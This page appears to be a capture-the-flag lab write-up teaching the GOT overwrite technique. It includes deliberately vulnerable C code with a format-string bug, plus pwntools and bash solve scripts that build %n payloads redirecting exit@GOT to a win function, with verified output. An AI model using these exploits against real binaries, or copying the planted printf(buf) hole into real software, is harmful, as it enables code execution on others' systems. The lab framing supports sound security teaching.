# GOT overwrite

> **Category:** PWN · Format string · **Difficulty:** Intermediate · **Owner:** P3 · **Lab demo:** `solves/s15_got_overwrite.py` (verified ✔, see [RESULTS.md](../../scripts/lab/RESULTS.md))
> **Related:** [Format string vulnerabilities](../format-string/README.md) · [Tcache poisoning (arbitrary allocation)](../tcache-poisoning/README.md) · [ret2dlresolve](../ret2dlresolve/README.md)
> **Practice first:** exercise P15 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview

- **What:** With partial RELRO the Global Offset Table is writable. Overwriting a GOT entry redirects every later call of that function (e.g. `exit` → `win`, `printf` → `system`).
- **Objective:** Use a write primitive (format string, arbitrary write) on a GOT entry.
- **Concepts:** PLT/GOT, lazy binding, RELRO levels, `%n` writes.
- **Typical difficulty:** Intermediate.

## Recognition

- `checksec`: Partial RELRO.
- A write primitive followed by a call through the PLT (`exit`, `puts`, `free`).
- Format string bug with input on the stack.

## Prerequisites

- `objdump -R` lists GOT entries; full RELRO makes them read-only.
- `%n` writes the number of printed characters; `%hn` 2 bytes, `%hhn` 1 byte.

## Tools

| Tool | When / why | Key command |
|---|---|---|
| pwntools | Drive the menu, pack addresses | `io.sendlineafter(b'> ', b'1')` |
| pwntools `fmtstr_payload` / `FmtStr` | Find the offset and build the %n writes | `fmtstr_payload(off, {got: win})` |
| objdump -R | GOT addresses | `objdump -R chall` |
| checksec | Which protections are on | `checksec --file=./chall` |

### Scripts and automation

- `challenges/pwn/scripts/pwn_triage.py ./chall` (protections, dangerous calls, win symbols, gadgets, suggested technique)

## Solving workflow

1. Confirm partial RELRO and pick a GOT entry called after the write.
2. Find the format offset (`AAAAAAAA%N$p` until 0x4141…).
3. Build the payload (short writes keep it small).
4. Trigger the call.

**If that fails:**
- Full RELRO → write a return address, a hook in the program, or use FSOP.
- `printf@GOT → system` then send `/bin/sh` as the next format string.

## Worked example (verified in the local lab)

`printf(buf)` with user input, followed by `exit(0)`; partial RELRO, no PIE.

Challenge files (`public/15/`): `15_got_overwrite.c`, `chall`, `common.h`, `flag.txt`

<!-- BEGIN lab-source src/15_got_overwrite.c -->
_Vulnerable code: `challenges/pwn/scripts/lab/src/15_got_overwrite.c`_

```c
#define WITH_FLAG_FUNCTION
#include "common.h"
/* GOT overwrite: partial RELRO keeps the GOT writable; a format string write turns exit@GOT into win. */
void win(void) { print_flag(); _exit(0); }
int main(void) {
    char buf[128];
    setup();
    printf("Feedback: ");
    fgets(buf, sizeof buf, stdin);
    printf(buf);                                                                    /* BUG */
    puts("");
    exit(0);
}
```
<!-- END lab-source src/15_got_overwrite.c -->

<!-- BEGIN demo-code s15 -->
_File: `challenges/pwn/scripts/lab/solves/s15_got_overwrite.py`_

```python
"""15 GOT overwrite: find the format-string offset of our buffer, then let pwntools build a %n payload that
writes win's address into exit@GOT. The program's exit(0) then jumps to win."""
from common import chall, start, step, show, done, find_flag, protections
from pwn import FmtStr, fmtstr_payload


elf, path, _ = chall("15")
show("protections", protections(elf))
show("exit@GOT", hex(elf.got["exit"]))
show("win", hex(elf.symbols["win"]))


def send_fmt(payload):
    _, p = start("15")
    p.sendlineafter(b"Feedback: ", payload)
    out = p.recvall(timeout=2)
    p.close()
    return out


step("FmtStr sends test strings until it finds which %N$p points at our own buffer")
offset = FmtStr(send_fmt).offset
show("offset", offset)
payload = fmtstr_payload(offset, {elf.got["exit"]: elf.symbols["win"]}, write_size="short")
show("payload length", len(payload))
out = send_fmt(payload)
done(find_flag(out))
```
<!-- END demo-code s15 -->

Output of the verified run:

<!-- BEGIN demo-output s15 -->
```text
$ python3 solves/s15_got_overwrite.py
protections: arch=amd64 RELRO=Partial canary=True NX=True PIE=False
    exit@GOT: 0x404040
    win: 0x4013b4
[*] FmtStr sends test strings until it finds which %N$p points at our own buffer
    offset: 6
    payload length: 40
[+] FLAG: FLAG{exit_now_means_win}
```
<!-- END demo-output s15 -->

**Why it works:** after the write, exit@GOT holds win's address, so the PLT stub for exit jumps to win.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s15 -->
_File: `challenges/pwn/scripts/lab/solves/s15_got_overwrite.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 15 GOT overwrite from a Kali terminal: find the format offset with a %N$p loop, read exit@GOT (objdump -R)
# and win (nm), then let pwntools' fmtstr_payload build the %hn writes.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
N=15; cd ../public/$N
for i in $(seq 1 20); do
  if printf 'AAAAAAAA%%%d$p\n' $i | ./chall | grep -q 0x4141414141414141; then off=$i; break; fi
done
got=$(objdump -R chall | awk '/ exit/{print $1}'); win=$(nm chall | awk '$3=="win"{print $1}')
echo "[*] format offset $off, exit@GOT 0x$got, win 0x$win"
python3 -c "import sys; from pwn import fmtstr_payload, context; context.arch='amd64'
sys.stdout.buffer.write(fmtstr_payload($off, {0x$got: 0x$win}, write_size='short') + b'\n')" | ./chall | grep -ao 'FLAG{[^}]*}' | tee /tmp/o$N
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/o$N | head -1)"
```
<!-- END demo-kali s15 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s15 -->
```text
$ bash solves/s15_got_overwrite.sh
[*] format offset 6, exit@GOT 0x0000000000404040, win 0x00000000004013b4
FLAG{exit_now_means_win}
[+] FLAG: FLAG{exit_now_means_win}
```
<!-- END demo-kali-output s15 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends

- Overwriting a function that is not called afterwards.
- Payload longer than the input buffer: use `write_size='short'`.

### Advanced techniques and variations

- Two-stage: first leak libc via `%s` on a GOT entry, then overwrite with `system`.
- Loop the program by overwriting `exit@GOT` with `main`.

## Quick reference

| Clue / situation | First action |
|---|---|
| Partial RELRO + format string | Overwrite a later-called GOT entry |
